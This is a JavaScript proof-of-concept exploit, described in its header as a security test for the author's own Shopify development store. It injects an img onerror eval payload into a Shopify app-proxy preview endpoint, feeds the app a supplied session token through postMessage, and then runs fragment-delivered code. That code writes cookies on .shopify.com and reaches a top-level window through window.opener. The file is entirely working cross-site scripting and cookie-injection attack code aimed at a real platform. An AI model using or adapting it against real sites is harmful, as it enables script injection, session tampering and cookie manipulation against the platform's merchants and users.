/* Test script for our own development store. Holds no secrets. */
var d0=document.getElementById('zq1648');d0.innerHTML='<p>Security test page of our own development store.</p><button id="zqgo">Open</button><pre id="zqlog" style="white-space:pre-wrap"></pre>';
(function(){
  /* #m=control|alert|frame|start|top & x=1 to delete & s=own app session & t=own app token */
  var p=new URLSearchParams(location.hash.slice(1)), m=p.get('m')||'control', L=document.getElementById('zqlog'), B=document.getElementById('zqgo');
  var O='https://mc-proxy.shopify.com';
  function log(x){L.textContent+=x+'\n';}
  if(m==='start'){ B.onclick=function(){ p.set('m','top'); window.open(location.pathname+'#'+p.toString(),'zqattack'); location.href=O+'/1251839/images/svg/InfoMinor.svg'; }; return; }
  B.remove();
  var c='zqtest='+m+'; Domain=.shopify.com; Path=/accounts/zq; Secure; SameSite=None'+(p.get('x')?'; Max-Age=0':''), code='alert(document.domain)';
  if(m==='frame') code='document.cookie='+JSON.stringify(c)+';parent.postMessage({zq:"frame wrote on "+document.domain},"*")';
  if(m==='top') code='('+function(c){
    var n=0,i=setInterval(function(){ n++; try{ var w=parent.opener,d=w.document; if(w.location.host===location.host&&d.readyState==='complete'){ clearInterval(i); d.cookie=c;
      parent.postMessage({zq:'top-level window written from '+document.domain,url:w.location.href,isTop:w.top===w},'*'); return; } }catch(e){ var er=String(e); }
      if(n>40){clearInterval(i);parent.postMessage({zq:'no same-origin opener',err:er},'*');} },500);
  }+')('+JSON.stringify(c)+')';
  var html=m==='control'?'<div id=content><b>control, no script</b></div>':'<div id=content><img src=x onerror="eval(decodeURIComponent(location.hash.slice(1)))"></div>';
  var u=O+'/1251839/etsydescriptionpreview?content='+encodeURIComponent(html)+'&embedded=1&host='+btoa(location.host+'/admin').replace(/=+$/,'')+'&session='+p.get('s');
  var f=document.createElement('iframe'), sent=0; f.style.cssText='width:100%;height:420px'; f.src=u;
  addEventListener('message',function(e){ if(e.origin!==O) return; var d=e.data||{}; if(d.zq){ log(JSON.stringify(d,null,1)); return; }
    var a=d.payload||{}; if(a.type==='APP::SESSION_TOKEN::REQUEST'){ log('token request answered '+(++sent));
      e.source.postMessage({type:'dispatch',payload:{type:'APP::SESSION_TOKEN::RESPOND',group:'SessionToken',payload:{sessionToken:p.get('t')}}},O);
      if(sent===1) setTimeout(function(){ log('fragment added'); f.src=u+'#'+encodeURIComponent(code); },5000); } });
  d0.insertBefore(f,d0.firstChild);
})();
